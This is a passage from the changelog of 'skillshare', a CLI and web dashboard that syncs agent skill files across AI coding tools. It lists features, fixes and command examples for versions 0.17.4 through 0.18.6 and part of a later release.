- **Folder target aggregation** — the Skills page grouped view now shows aggregated target info on each folder row. If all skills share the same target, it shows that target; mixed targets show the union with a warning badge; `All` is shown when no targets are set
  - Compact display: folders with 4+ targets show `N targets` with full list in tooltip

- **Bulk set target** — right-click any folder to set or remove the target for all skills in that subtree at once
  ```
  Right-click folder → Available in... → claude
  ```
  Writes `metadata.targets` to every SKILL.md in the folder. Selecting `All` removes the field. Disabled skills are skipped

- **Single skill target editing** — right-click any skill in grouped or grid view, or use the inline `Available in` dropdown in table view, to change which targets receive that skill

#### Right-Click Context Menu

- **Context menu on all views** — right-click skills in grouped, grid, or table view for quick actions:
  - **Available in...** — submenu to set target (hover-expand with 180ms intent delay)
  - **View Detail** — navigate to skill detail page
  - **Enable / Disable** — toggle skill visibility
  - **Uninstall** — with confirmation dialog

- **Folder context menu** — right-click folders in grouped view for `Folder available in...` (batch target) — only target actions, no uninstall

- **Submenu pattern** — top-level items with sub-options expand on hover. Future actions (e.g. Move, Rename) can be added as flat items alongside

#### Table View Improvements

- **Inline target selector** — the table now has an `Available in` column with an inline dropdown for one-click target switching — no context menu needed
- **Actions column** — `⋯` button opens a flat menu with View Detail, Enable/Disable, and Uninstall
- **Simplified layout** — reduced from 7 columns to 5 by merging Path and Source into the Name cell. Path shows as a subtitle when different from the name; source shows as a clickable globe icon linking to the repo
- **Persistent page size** — the selected page size (10/25/50) is remembered across sessions

#### UX Polish

- **Right-click tip banner** — a one-time dismissible tip appears on first visit, explaining that right-click is available for actions. Styled with playful theme support (wobble borders, paper-warm background, slight tilt)
- **Optimistic updates** — all mutations (set target, enable/disable, uninstall) update the UI instantly with automatic rollback on error
- **Active item highlight** — when a context menu is open, the targeted skill or folder gets a hover-matching highlight

### Bug Fixes

- **Config page dashed border clipping** — in playful theme, the Structure panel's dashed borders were cut off at the right edge because the panel wrapper kept `overflow-hidden` after expanding. Now uses `overflow-visible` when expanded

- **Tracked repos in project-mode dashboard** — the Web UI dashboard now shows tracked repositories when running in project mode (`skillshare ui -p`), with Update and Uninstall actions

- **Nested tracked repo update and uninstall** — repos installed with a nested path (e.g. `org/_team-skills`) can now be updated and uninstalled from both the CLI and Web UI. Previously, the server failed to resolve nested repo paths for these operations

- **Project-mode uninstall cleans correct `.gitignore`** — uninstalling a tracked repo in project mode now removes entries from `.skillshare/.gitignore` instead of the global source `.gitignore`. Previously, stale ignore rules were left behind

- **Registry prune no longer affects sibling repos** — uninstalling a nested tracked repo (e.g. `org/_team-skills`) no longer accidentally removes registry entries belonging to a sibling with the same basename (e.g. `dept/_team-skills`)

- **Nested trash lifecycle** — trash, restore, cleanup, and listing now work correctly for nested tracked repo names. Parent directories are created on restore and cleaned up after expiry

- **Dashboard tracked repo row polish** — status indicators (`clean` / `modified`) moved next to the repo name as compact badges. Action buttons use a smaller `xs` size to reduce visual weight

- **Bulk target folder matching** — setting targets on a folder with a trailing slash (e.g. `frontend/`) no longer silently skips all skills. The server now normalizes folder paths before matching

- **Doctor version detection** — `skillshare doctor` no longer reports `! Skill: missing version` when the version is stored under `metadata.version` in the SKILL.md frontmatter. Previously, the inline parser only checked for a top-level `version:` key

- **Target display on Skills page** — the Skills page now correctly shows saved targets for each skill. Previously, the API did not parse SKILL.md frontmatter, so targets always appeared as `All` even after being set

- **Target editing respects tracked repos** — setting targets via the context menu or batch folder action now skips tracked-repo skills. Previously, writing to SKILL.md inside a tracked repo would make the repo dirty and block future updates. Audit hash integrity is also preserved after target edits

- **Uninstall Repo from context menu** — right-clicking a tracked-repo skill now shows `Uninstall Repo` instead of the individual `Uninstall` action (which would always fail with an error)

- **Enable/disable with glob patterns** — enabling a skill that was disabled by a glob or directory pattern in `.skillignore` (or `.skillignore.local`) now correctly returns an error with guidance, instead of silently showing a success toast while the skill stays disabled

- **Disabled tracked skills stay in Tracked view** — disabling a tracked-repo skill via `.skillignore` no longer removes it from the Tracked tab. The discovery engine now correctly preserves the `isInRepo` flag for all disabled skills

## [0.18.6] - 2026-04-01

### Bug Fixes

- **UI batch uninstall now removes nested skill registry entries** — previously, uninstalling grouped skills (e.g. `frontend/vue/vue-best-practices`) from the Web UI left stale entries in `registry.yaml` because the flat name (`__`) didn't match the stored path name (`/`). Uninstall now tracks the exact resolved path for accurate cleanup

- **Sync prunes stale registry entries** — `skillshare sync` and the Web UI Sync page now automatically remove `registry.yaml` entries for skills that no longer exist in the source directory. Covers manual deletions, not just `uninstall`. Skills hidden by `.skillignore` are preserved

- **Uninstall page search works as substring match** — typing `matt` in the filter box now matches `mattpocock/tdd` (substring search). Previously, only glob patterns like `*matt*` worked. Glob syntax (`*`, `?`) still works when present

- **Uninstall page shows path format** — the confirmation dialog and result summary now display `frontend/vue/vue-best-practices` instead of `frontend__vue__vue-best-practices`

- **Updates page removes redundant status line** — the "0 repo(s) and 20 skill(s) already up to date" line no longer appears when everything is already current (the empty state already says this)

## [0.18.5] - 2026-04-01

### New Features

- **`--help` for all commands** — every command now supports `--help` / `-h` to show usage info, flags, and examples. Previously, commands like `push`, `pull`, `sync`, `status`, `collect`, `doctor`, and `ui` would execute instead of showing help when `--help` was passed
  ```bash
  skillshare push --help     # shows usage instead of pushing
  skillshare sync -h         # shows flags and examples
  skillshare ui --help       # shows port/host options
  ```

## [0.18.4] - 2026-03-31

### New Features

#### Branch Support (`--branch` / `-b`)

- **Install from a specific branch** — new `--branch` / `-b` flag lets you clone from any branch instead of the remote default:
  ```bash
  skillshare install github.com/team/skills --branch develop --all
  skillshare install github.com/team/skills --track --branch frontend
  ```
  - Works with both tracked repos (`--track`) and regular skill installs
  - Branch is persisted in metadata — `update` and `check` automatically use the correct branch
  - Same repo on different branches: use `--name` to avoid collisions:
    ```bash
    skillshare install github.com/team/skills --track --branch frontend --name team-frontend
    skillshare install github.com/team/skills --track --branch backend --name team-backend
    ```
  - Supported in project mode (`-p`) and config-driven rebuild (`skillshare install` with no args)
  - `registry.yaml` stores the branch for cross-device reproducibility

- **Branch in Web UI** — the Install form shows a Branch input field (inline with Source) when a git source is detected. Skills page shows a branch badge on cards, and the Skill Detail page includes branch in the metadata section

- **Branch in CLI list** — `skillshare list` detail panel shows the tracked branch when non-default

- **Branch-aware check** — `skillshare check` compares against the correct remote branch ref, not just HEAD. JSON output includes a `branch` field for tracked repos

#### Sync Accuracy

- **Accurate skill counts on Targets page** — the expected skill count now reflects what sync actually resolves (after name collision and validation filtering), instead of the raw source count. Previously, targets using `standard` naming could show `39032/64075 shared` when all resolved skills were actually in sync

- **Skipped skill visibility** — when skills are excluded by naming validation or collisions, the Targets page and Sync page now show a summary (e.g. "12345 skill(s) skipped, 456 name collision(s)") instead of silently dropping them. Suggests switching to `flat` naming to include all skills

#### Target Naming Mode

- **`target_naming` config option** — choose how synced skill directories are named in targets. Set globally or per-target:
  ```yaml
  target_naming: standard    # use SKILL.md name as directory name
  targets:
    claude:
      skills:
        target_naming: flat  # override: keep flattened prefix (default)
  ```
  - `flat` (default) — nested skills like `frontend/dev` become `frontend__dev` in targets
  - `standard` — uses the SKILL.md `name` field directly (e.g. `dev`), following the [Agent Skills specification](https://agentskills.io/specification)
  - Standard mode validates that SKILL.md names match their directory name, warns and skips invalid skills
  - Name collisions (e.g. two skills both named `dev`) are detected and both are skipped with a warning
  - Switching from `flat` to `standard` automatically migrates existing managed entries (symlinks and copies are renamed in place)
  - If a local skill already occupies the bare name, the legacy flat entry is preserved with a warning
  - `target_naming` is ignored in `symlink` mode (the entire source directory is linked)

- **Collision output redesigned** — name conflict warnings are now deduplicated across targets and displayed as a compact summary instead of repeating each collision per target

#### Folder Tree View (Web UI)

- **Skills folder tree** — the second layout on `/skills` is now a true folder tree with multi-level expand/collapse, matching your actual directory structure from `--into`:
  - Click any folder to expand/collapse its children
  - **Expand All / Collapse All** buttons in the toolbar
  - **Sticky folder header** — scrolling through a long folder keeps the folder name pinned at the top; click it to jump back
  - **Search-aware** — filtering or searching auto-expands all matching folders; clearing restores your previous collapse state
  - **Hover tooltip** on skill rows shows path, source, and install date (follows cursor, 1.5s delay)
  - Collapse state persists across page reloads via localStorage
  - Virtualized rendering handles 10,000+ skills with no performance impact

- **Skill detail button layout** — the Enable/Update/Uninstall buttons no longer wrap awkwardly on narrow screens

#### Agent Target Paths

- **Agent-specific paths** — targets that support agents (Claude, Cursor, OpenCode, Augment) now declare separate `agents:` paths in their configuration. This is groundwork for upcoming agent sync support

#### GitHub Actions

- **`setup-skillshare` action** — install skillshare in CI with a single step:
  ```yaml
  - uses: runkids/setup-skillshare@v1
  ```

### Bug Fixes

- **CLI sync output no longer floods terminal** — targets with thousands of naming validation warnings (common with `standard` naming and large skill sets) now print a compact summary instead of one line per skipped skill
- **Target dropdown lag removed** — changing sync mode or target naming in the Web UI Targets page now updates instantly via optimistic cache update, instead of waiting 2 seconds for the API round-trip

### Performance

- **Cached branch lookups** — `skillshare list` caches `git` branch queries per tracked repo, so listing 500 skills from the same repo runs 1 git command instead of 500

## [0.18.3] - 2026-03-29

### New Features

#### Enable / Disable Skills

- **`skillshare enable` / `skillshare disable`** — temporarily hide skills from sync without uninstalling them. Adds or removes patterns in `.skillignore`:
  ```bash
  skillshare disable draft-*        # hide from sync
  skillshare enable draft-*         # restore
  skillshare disable my-skill -p    # project mode
  skillshare disable my-skill -n    # dry-run preview
  ```

- **TUI toggle** — press `E` in `skillshare list` to toggle the selected skill's enabled/disabled state. The change is written immediately without leaving the TUI. Disabled skills show a red **disabled** badge in the detail panel and a `[disabled]` suffix in compact view

- **Web UI toggle** — the Skill Detail page now shows an Enable/Disable button. The REST API exposes `POST /api/skills/{name}/enable` and `POST /api/skills/{name}/disable` endpoints

#### Target Config — Skills Sub-Key

- **Per-resource-type configuration** — target configs now support a `skills` sub-key with its own `path`, `mode`, `include`, and `exclude` settings. Existing flat-field configs are auto-migrated on first load — no manual editing needed:
  ```yaml
  targets:
    claude:
      skills:
        path: ~/.claude/skills
        mode: merge
  ```

#### Upgrade Improvements

- **Auto-sudo for protected paths** — `skillshare upgrade` now auto-detects when the binary is in a write-protected directory (e.g., `/usr/local/bin`) and transparently re-executes with `sudo` (#105)

### Bug Fixes

- Fixed `diff` showing skills with unsupported `targets` values (e.g., `targets: ["*"]`) as "source only" pending items — these skills are now correctly filtered out, matching the behavior of `sync`
- Fixed `collect` ignoring inherited sync mode when a target's mode was set at the global level — the command now resolves the effective mode before deciding whether to scan for local skills
- Fixed `collect` using a stale manifest after switching a target from `copy` to `merge` mode
- Fixed `pull` info message referencing `git stash` instead of `git stash -u`
- Fixed config migration writing directly to the config file — now uses atomic write-to-temp + rename to prevent corruption on disk errors

## [0.18.2] - 2026-03-28

### New Features

#### Update Page Improvements

- **Sticky progress bar** — the Update page now shows a real-time progress bar during batch updates with percentage, completed/total count, and ETA. The bar stays pinned to the top while scrolling through the item list

- **Auto-scroll to active item** — during batch updates, the page automatically scrolls to the item currently being updated so you can follow the progress without manual scrolling

- **Purge stale skills** — when a skill fails to update because its subdirectory no longer exists in the repository, a **Purge** button appears instead of Force Retry. Clicking it removes the stale skill from your source directory

#### Analyze & Install UX

- **Install picker improvements** — the skill picker modal in Install and Analyze pages now auto-focuses the search field, shows clearer skill descriptions, and handles keyboard navigation better

- **Tooltip enhancements** — tooltips across the dashboard now follow the cursor and stay within viewport bounds

### Bug Fixes

- Fixed analyze page crash when a target has no skills (null targets array from API)
- Fixed redundant path line showing in the skill detail dialog on the Analyze page
- Fixed install source field not clearing after a successful installation

## [0.18.1] - 2026-03-27

### New Features

#### Analyze — Filter & Token Budget

- **`--filter` flag** — filter skills by name or group path with case-insensitive substring matching. Works across all output modes:
  ```bash
  skillshare analyze claude --json --filter frontend   # JSON with filtered_summary
  skillshare analyze --filter marketing                 # TUI with pre-populated filter
  ```

- **Dynamic token subtotals** — the TUI stats line and Web UI now show always-loaded, on-demand, and total token sums for the current filtered set. In the TUI, the format changes to `5/50 skills` when a filter is active

- **Web UI filtered summary bar** — when searching or filtering on the Analyze page, a summary bar appears above the table with token counts per category. The bar slides in/out with a smooth animation

- **JSON `filtered_summary`** — when `--filter` is used with `--json`, the output includes `filter`, `matched_count`, `total_count`, and a `filtered_summary` object with `always_loaded`, `on_demand`, and `total` token counts

#### Registry Location

- **Registry moved to source directory** — `registry.yaml` now lives at `~/.config/skillshare/skills/registry.yaml` (inside the source directory) instead of `~/.config/skillshare/registry.yaml`. This means `git sync` automatically includes the registry, so tracked skill metadata is preserved across machines. Migration is automatic on first run (#103)

### Bug Fixes

- **`init --remote` skips skill prompt** — when `init --remote` clones a repo that already contains skills, the interactive "choose skills to install" prompt is now skipped since the remote already defines the skill set (#102)

### Improvements

- **Analyze Web UI polish** — improved empty state with icon and helper text, fixed table height to prevent layout jumps when filtering, lint filter badge now shows readable rule names (e.g., "No Trigger Phrase" instead of `no-trigger-phrase`)

## [0.18.0] - 2026-03-26

### New Features

#### Analyze Command — Context Window & Skill Quality

- **`skillshare analyze`** — new command that calculates context window token usage for each target's skills. Shows two layers of cost: "always loaded" (name + description, loaded every request) and "on-demand" (skill body, loaded when triggered). Token estimates use `chars / 4`:
  ```bash
  skillshare analyze               # interactive TUI
  skillshare analyze claude        # single target (auto-verbose)
  skillshare analyze --verbose     # top 10 largest descriptions
  skillshare analyze --json        # machine-readable output
  skillshare analyze -p            # project mode
  ```

- **Skill quality lint** — `analyze` runs 7 built-in lint rules against every skill, checking SKILL.md structure and description quality:
  - **Errors**: missing `name`, missing `description`, empty body
  - **Warnings**: description too short (<50 chars), too long (>1024 chars), near limit (900–1024), missing trigger phrases (e.g., "Use when…")

  Lint issues appear in the TUI (✗ for errors, ⚠ for warnings) and in `--json` output as `lint_issues` per skill

- **Interactive TUI** — full-screen bubbletea TUI with left skill list and right detail panel. Features include:
  - Color-coded dots (red/yellow/green by percentile) indicating relative token cost
  - **Tab/Shift+Tab** to switch between targets; identical targets are merged into groups
  - **`/`** to filter skills, **`s`** to cycle sort (tokens↓ → tokens↑ → name A→Z → Z→A)
  - Quality section in detail panel showing all lint findings with icons

- **`--no-tui` flag** — disable the interactive TUI and print plain text summary

#### Web UI — Analyze Page

- **Analyze dashboard** — new page in the web dashboard showing per-target token usage with a chart, skill table with token breakdown, and lint issue indicators
- **Skill detail token breakdown** — the Skill Detail page now shows always-loaded and on-demand token counts
- **`GET /api/analyze` endpoint** — REST API returning per-target context analysis with lint issues, skill paths, tracked status, and descriptions

#### Web UI — Update Page Improvements

- **Sticky search filter** — the search input on the Update page now sticks to the top when scrolling, making it easy to filter skills in long lists
- **SplitButton actions** — Update page action buttons replaced with a SplitButton component for cleaner interaction

### Improvements

- **Unified dialog styling** — all modal dialogs (Confirm, File Viewer, Hub Manager, Keyboard Shortcuts, Skill Picker, Sync Preview, Update) now share consistent styling via a shared `DialogShell` component

## [0.17.11] - 2026-03-25

### New Features

#### Extras — Flatten Option

- **`flatten` for extras targets** — when `flatten: true` is set on an extras target, all files from subdirectories are synced directly into the target root instead of preserving the directory structure. This is useful for AI tools (e.g., Claude Code's `/agents`) that only discover files at the top level:
  ```yaml
  extras:
    - name: agents
      targets:
        - path: ~/.claude/agents
          flatten: true    # source/curriculum/tactician.md → target/tactician.md
  ```

- **`--flatten` flag for `extras init`** — enable flatten when creating a new extra:
  ```bash
  skillshare extras init agents --target ~/.claude/agents --flatten
  ```

- **`--flatten` / `--no-flatten` for `extras mode`** — toggle flatten on existing targets:
  ```bash
  skillshare extras agents --flatten
  skillshare extras agents --no-flatten
  ```

- **Flatten in TUI wizard** — the `extras init` interactive wizard now includes a "Flatten files into target root? (y/N)" step after mode selection (skipped for symlink mode)

- **Filename collision handling** — when flatten causes files from different subdirectories to share the same name (e.g., `team-a/agent.md` and `team-b/agent.md`), the first file wins (sorted alphabetically) and subsequent collisions are skipped with a warning

- **`F` flatten toggle in TUI** — press `F` in the extras list TUI to toggle flatten on/off for a target. Single-target extras toggle directly; multi-target extras show a target picker first

#### Web UI — Flatten Support

- **Flatten checkbox** — the Extras page shows a flatten checkbox per target, both when creating extras and on existing targets. Disabled when mode is symlink
- **Config editor validation** — the YAML config editor warns when `flatten: true` is combined with `mode: symlink`
- **Target name field docs** — clicking a target name in the config editor (both `name: claude` and short-form `- agents`) now shows the correct "target name" documentation instead of unrelated field docs

## [0.17.10] - 2026-03-24

### New Features

- **Update notification in Web UI** — a dialog appears on first visit when a newer CLI or skill version is available. Shows current and latest versions with a copyable `skillshare upgrade` command. Dismissed once per browser session

### Bug Fixes

- **Skill cards equal height** — skill cards on the Skills page now stretch to equal height within each row
- **Tour step target fix** — the skill-filters tour step now correctly highlights its target element

## [0.17.9] - 2026-03-20

### New Features

- **Force toggle on Extras page** — a new Force button in the Extras page header lets you overwrite existing files when the sync mode has changed. Hover for a tooltip explaining what it does. Previously, skipped files could only be force-synced via the CLI (`skillshare sync extras --force`)

### Bug Fixes

- **Config page assistant panel now scrollable** — the right-side Structure/Diff panel now has a fixed 500px content area matching the editor height, enabling vertical scrolling when the YAML structure is long
- **Removed false "Unknown target" warnings** — the config editor no longer flags custom target names as unknown. Target names are user-defined and freely configurable — any name is valid
- **Audit rules assistant panel scrollable** — same fixed-height scrolling fix applied to the Audit Rules page's assistant panel
- **Extras sync API response key** — fixed the JSON response key from `results` to `extras`, which prevented the Extras page from displaying sync results

### Improvements

- **Richer `targets` field docs** — the `targets` field documentation example now shows all sub-fields (`path`, `mode`, `include`, `exclude`) with multiple targets
- **Filter Studio virtual scrolling** — the skill preview list now uses virtual scrolling for smooth performance with large skill collections
- **Force auto-resets after sync** — the Force option on both the Sync and Extras pages automatically disables after a successful sync, preventing accidental overwrites on subsequent runs
- **Smarter skip toast** — when extras files are skipped, the toast suggests "enable Force to override" instead of a CLI command. If Force is already enabled, the hint is omitted

## [0.17.8] - 2026-03-19

### New Features

#### Extras — Configurable Source Paths

- **Custom extras source directory** — extras source paths are now configurable instead of hardcoded. Add `extras_source` to `config.yaml` to set a global default, or use per-extra `source` for individual overrides:
  ```yaml
  extras_source: ~/my-extras               # all extras default to here
  extras:
    - name: rules
      source: ~/company-shared/rules       # this one overrides extras_source
      targets:
        - path: ~/.claude/rules
    - name: commands                        # uses extras_source (~/my-extras/commands/)
      targets:
        - path: ~/.cursor/commands
  ```
  Resolution priority: per-extra `source` > `extras_source` > default (`~/.config/skillshare/extras/<name>/`)

- **`--source` flag for `extras init`** — specify a custom source directory when creating an extra:
  ```bash
  skillshare extras init rules --target ~/.claude/rules --source ~/company-shared/rules
  ```

- **Source input in TUI wizard** — the `extras init` interactive wizard now includes a source directory step between name and target input. Leave empty to use the default

- **`extras source` command** — show or set the global `extras_source` directory from the CLI instead of editing `config.yaml` manually:
  ```bash
  skillshare extras source                          # show current value
  skillshare extras source ~/company-shared/extras  # set new value
  ```

- **`--force` flag for `extras init`** — overwrite an existing extra without needing to `extras remove` first:
  ```bash
  skillshare extras init rules --target ~/.cursor/rules --force
  ```

- **`--source` rejected in project mode** — `extras init --source` now returns a clear error in project mode instead of silently ignoring the flag. Project mode always uses `.skillshare/extras/<name>/`

- **`source_type` in JSON output** — `extras list --json` and `GET /api/extras` now include a `source_type` field (`per-extra`, `extras_source`, or `default`) indicating which level resolved the source path

#### Web UI — Extras Source

- **Source type badge** — the Extras page shows a `(per-extra)` or `(extras_source)` badge next to non-default source paths
- **Source input in Add Extra modal** — optional "Source path" field when creating extras from the dashboard
- **API accepts `source` field** — `POST /api/extras` now accepts an optional `source` field in the request body

#### Web UI — Config Editor Assistant Panel

- **Context-aware assistant panel** — the Config page now has a right-side panel that shows relevant information as you edit `config.yaml`:
  - **Field docs** — move your cursor to any field and see its description, type, allowed values, and an example snippet. Covers all 28+ config fields (source, mode, targets, extras, audit, hub, log, tui, gitlab_hosts, and sub-fields)
  - **Structure tree** — visual outline of your YAML structure with line numbers. Click any node to jump to that line in the editor
  - **Real-time validation** — inline error markers for YAML syntax errors. Schema validation warns about unknown target names (with typo suggestions), invalid sync modes, and invalid audit settings
  - **Diff preview** — see what changed since last save, with colored add/remove lines. Includes a "Revert All" button to reset to the last saved version
  - The panel auto-switches between views by priority (errors → field docs → structure), or lock to Structure/Diff via the bottom bar
  - Collapse the panel with the toggle button or `Cmd+B`; save with `Cmd+S`
- **Empty config guide** — when the editor is empty, the panel shows all available top-level fields as a quick reference
- **`.skillignore` panel** — the `.skillignore` tab shows a simplified panel with change count and the list of currently ignored skills (from all sources, including tracked repos)

#### Web UI — Audit Rules Assistant Panel

- **YAML editor assistant panel** — the Audit Rules page's YAML editor now has the same assistant panel as the Config page:
  - **Field docs** — cursor-aware documentation for all audit rule fields (id, severity, pattern, message, regex, exclude, enabled) with allowed values and examples
  - **Regex tester** — move your cursor to a `regex:` field and the panel auto-switches to an inline regex tester. Paste test lines and see match results instantly with highlighted matches. Supports `(?i)` flag conversion from Go to JavaScript
  - **Real-time validation** — warns about invalid severity values, uncompilable regex patterns (with Go-specific syntax detection), and YAML syntax errors
  - **Structure tree + Diff preview** — same as Config editor
  - Three bottom-bar locks: Structure / Diff / **Test**
- **Save button in header** — the Save button is now in the page header (top-right) for better visibility

### Bug Fixes

- **`.skillignore` save no longer shows sync preview banner** — the "Preview Sync" prompt after save is now only shown for `config.yaml` changes, not `.skillignore`
- **Tracked repo ignores visible without root `.skillignore`** — previously, if the root `.skillignore` file didn't exist, the API returned no ignore stats at all, hiding tracked repos' own `.skillignore` entries. Now always reports all ignored skills regardless of whether a root file exists
- **Dirty state guard on tab switch** — switching between `config.yaml` and `.skillignore` tabs with unsaved changes now shows a confirmation dialog instead of silently discarding edits

## [0.17.7] - 2026-03-19

### New Features

#### Web UI — Uninstall Skills Page

- **Batch uninstall from the dashboard** — a new "Uninstall Skills" page lets you remove multiple skills at once with filtering and multi-select. Filter by group directory, glob pattern (`*react*`, `frontend/*`), or type (Tracked / GitHub / Local), then check the skills you want to remove and confirm:
  - Group dropdown narrows to a specific directory
  - Glob pattern input with real-time matching (supports `*` and `?`)
  - Type filter tabs with counts (matching the Skills page style)
  - Select All / Deselect All for the current filtered view
  - Tracked repos auto-escalate — selecting any skill inside a tracked repo selects the entire repo, with a force option for uncommitted changes
  - Results show per-item success/failure with a "Run sync" reminder
- **Batch uninstall API** — `POST /api/uninstall/batch` accepts multiple skill names in a single request with skip-and-continue semantics. Includes registry cleanup, config reconciliation, and `.gitignore` batch removal — matching the CLI's behavior

#### TUI — Target Remove Action

- **Remove targets with `R` key** — the target list TUI (`skillshare list --targets`) now supports pressing `R` to remove a target from your config

### Bug Fixes

- **Sidebar no longer shifts on long skill lists** — fixed a layout issue where scrolling to the bottom of the Skills page caused the sidebar to shift horizontally

## [0.17.6] - 2026-03-19

### Bug Fixes

- **Sync auto-creates missing target directories with notification** — v0.17.5 introduced a strict check that blocked sync when a target directory didn't exist (e.g., `~/.claude/skills` on a fresh Claude Code install). This prevented first-time users from syncing without manually creating directories ([#87](https://github.com/runkids/skillshare/issues/87)). Sync now auto-creates missing directories and shows what it did:
  ```
  ✓ claude: merged (99 linked, 0 local, 0 updated, 0 pruned)
  ℹ   Created target directory: ~/.claude/skills
  ```
  Dry-run mode previews which directories would be created without actually creating them
- **`skillshare init` creates target directories** — when `init` detects an installed CLI tool (e.g., `~/.claude/` exists) but the skills subdirectory is missing, it now creates it automatically instead of leaving it as "not initialized"

### Web UI

- **Sync Preview shows directory creation** — the Config → Preview Sync modal and the Sync page now display a "directory created" or "directory will be created" badge per target when a target directory is auto-created
- **Sync Preview stays open after sync** — the Config → Preview Sync → Sync Now flow now shows sync results in the modal with a "Sync Complete" banner instead of immediately closing. This gives you time to review what changed before dismissing

## [0.17.5] - 2026-03-18

### New Features

#### Config Save Validation

- **Semantic validation on config save** — `PUT /api/config` now validates config semantics before writing, not just YAML syntax. Invalid configs return HTTP 400 with a descriptive error instead of saving silently and failing at sync time:
  - Source path must exist and be a directory
  - Sync mode must be `merge`, `symlink`, or `copy` (global and per-target)
  - Target paths must exist and be directories
- **CLI validation before sync** — `skillshare sync` validates config before starting. Invalid source path or sync mode exits immediately with a clear error instead of a cryptic filesystem error mid-sync
- **Config save warnings** — when saving config with non-fatal issues, the API returns `{ success: true, warnings: [...] }`. The Config page shows a warning toast with details

#### Sync Safety — No Auto-Create

- **Sync no longer auto-creates target directories** — previously, `sync` would silently `mkdir -p` any missing target path. This masked typos (e.g., `~/.cusor/skills` instead of `~/.cursor/skills`). Now sync fails fast with a clear error:
  ```
  Error: target directory does not exist: /home/user/.cusor/skills
  ```
  This applies to all sync modes (merge, copy, symlink conversion) and also to `--dry-run`
- **Dry-run path validation** — `sync --dry-run` now detects missing target paths and reports errors, matching the behavior of a real sync. Previously dry-run skipped existence checks

#### Web UI — Sync Warnings

- **Sync pre-check warnings** — the sync API response now includes a `warnings` field surfacing issues like empty source directories or missing target paths. Warnings appear as a yellow banner on the Sync page and in the Sync Preview modal
- **Dashboard full paths** — the Source Directory card on the Dashboard now shows the full absolute path instead of abbreviating with `~/`

#### Web UI — Config Save → Sync Preview

- **Preview Sync from Config page** — after saving `config.yaml` or `.skillignore`, a banner appears above the editor offering to preview what sync will do. Click "Preview Sync" to open a modal showing a dry-run per target — which skills will be linked, updated, or pruned — before committing to the real sync:
  ```
  Save config → Banner: "Config updated — preview what sync will do?"
    → Modal shows dry-run results per target (compact badge view)
    → "Sync Now" to confirm, or Cancel to walk away
  ```
  The banner auto-dismisses when you start editing again. Handles edge cases: no targets configured, everything already in sync, API errors with retry, and a refresh button to re-run the dry-run

#### Web UI — Base Path for Reverse Proxy

- **`--base-path` flag** — serve the Web UI under a sub-path behind a reverse proxy (e.g., Nginx, Caddy):
  ```bash
  skillshare ui --base-path /skillshare    # UI at http://host/skillshare/
  ```
  Also configurable via `SKILLSHARE_UI_BASE_PATH` environment variable. All API routes, static assets, and client-side navigation automatically adjust to the base path

#### Skill Design Patterns — `skillshare new` Wizard

- **Design pattern templates** — `skillshare new` now offers five structural design patterns for your skills, each with a tailored SKILL.md template and recommended directory structure:

  | Pattern | Description |
  |---------|-------------|
  | `tool-wrapper` | Teach agent how to use a library/API |
  | `generator` | Produce structured output from a template |
  | `reviewer` | Score/audit against a checklist |
  | `inversion` | Agent interviews user before acting |
  | `pipeline` | Multi-step workflow with checkpoints |

- **Interactive wizard** — running `skillshare new my-skill` without flags launches a TUI wizard that guides you through pattern, category, and directory scaffolding. Esc goes back to the previous step:
  ```bash
  skillshare new my-skill              # Interactive wizard
  skillshare new my-skill -P reviewer  # Skip wizard, use reviewer pattern directly
  skillshare new my-skill -P none      # Plain template (previous behavior)
  ```
- **Category tagging** — optionally tag your skill with a use-case category (library, verification, data, automation, scaffold, quality, cicd, runbook, infra) stored as a `category:` frontmatter field
- **Scaffold directories** — when using a pattern, the wizard offers to create recommended subdirectories (`references/`, `assets/`, `scripts/`) with `.gitkeep` placeholders. Auto-created when using `-P`

#### Web UI — New Skill Wizard

- **Create skills from the dashboard** — the Skills page now has a **"+ New Skill"** button that opens a step-by-step wizard at `/skills/new`:
  ```
  Name → Pattern → Category → Scaffold → Confirm
  ```
  The wizard dynamically skips steps based on your choices — selecting "none" pattern goes straight to confirm. Pattern and category selection use card grids with descriptions. Scaffold directories are toggle cards (all on by default). On success, navigates to the new skill's detail page
- **`GET /api/skills/templates`** — new endpoint returning available patterns and categories. Used by the wizard, also available for custom integrations
- **`POST /api/skills`** — new endpoint to create a skill with name, pattern, category, and scaffold directories. Validates name format, checks for duplicates (409), and validates scaffold dirs against the pattern's allowed list

#### `.skillignore.local` — Local Override

- **`.skillignore.local`** — a local-only override file that works alongside `.skillignore`. Place it in the same directory (source root or tracked repo root) to override patterns without modifying the shared `.skillignore`:
  ```bash
  # _team-repo/.skillignore blocks private-*
  # _team-repo/.skillignore.local un-ignores your own:
  echo '!private-mine' > _team-repo/.skillignore.local
  skillshare sync   # private-mine is now discovered
  ```
  Patterns from `.skillignore.local` are appended after `.skillignore`, so `!negation` rules naturally override the base file. Works at both the source root and repo level
- **CLI indicators** — `sync`, `status`, and `doctor` show `.local active` when a `.skillignore.local` is in effect. JSON output includes `.local` file paths in the `files` array

#### `metadata.targets` — Ecosystem-Aligned Frontmatter

- **`metadata.targets`** — the `targets` field in SKILL.md can now be placed under a `metadata:` block, aligning with the emerging agent skill ecosystem convention used across 30+ AI CLI tools:
  ```yaml
  ---
  name: claude-prompts
  description: Prompt patterns for Claude Code
  metadata:
    targets: [claude]
  ---
  ```
  The top-level `targets:` format continues to work. If both are present, `metadata.targets` takes priority. This is a backward-compatible change — existing skills require no modification

#### New Target: Hermes Agent

- **Hermes Agent** — [Nous Research](https://hermes-agent.nousresearch.com/)'s CLI is now a built-in target (56+ total). Global: `~/.hermes/skills`, Project: `.hermes/skills`

## [0.17.4] - 2026-03-17

### New Features

#### Doctor JSON Output

- **`doctor --json`** — structured JSON output for CI pipelines and automation. Returns per-check results with status, message, and details:
  ```bash
  skillshare doctor --json
  skillshare doctor --json | jq '.summary'          # Quick summary
  skillshare doctor --json | jq -e '.summary.errors == 0'  # CI gate
  ```
  Exit code 1 when errors are found, 0 for warnings-only or all-pass

#### Web UI — Health Check Page

- **Health Check page** — new dashboard page at `/doctor` showing environment diagnostics with summary cards (pass/warnings/errors), filter toggles, expandable check details, and version info. Access from the sidebar under "System → Health Check"
- **`GET /api/doctor`** — new API endpoint returning the same structured JSON as `doctor --json`

#### Root-Level .skillignore

- **Root-level `.skillignore`** — place a `.skillignore` file in the source root (e.g. `~/.config/skillshare/skills/.skillignore`) to hide skills and directories from all commands. Previously `.skillignore` only worked inside tracked repos (`_repo/.skillignore`); now it works at both levels:
  ```bash
  # ~/.config/skillshare/skills/.skillignore
  draft-*          # Hide all draft skills
  _archived/       # Hide entire directory
  ```
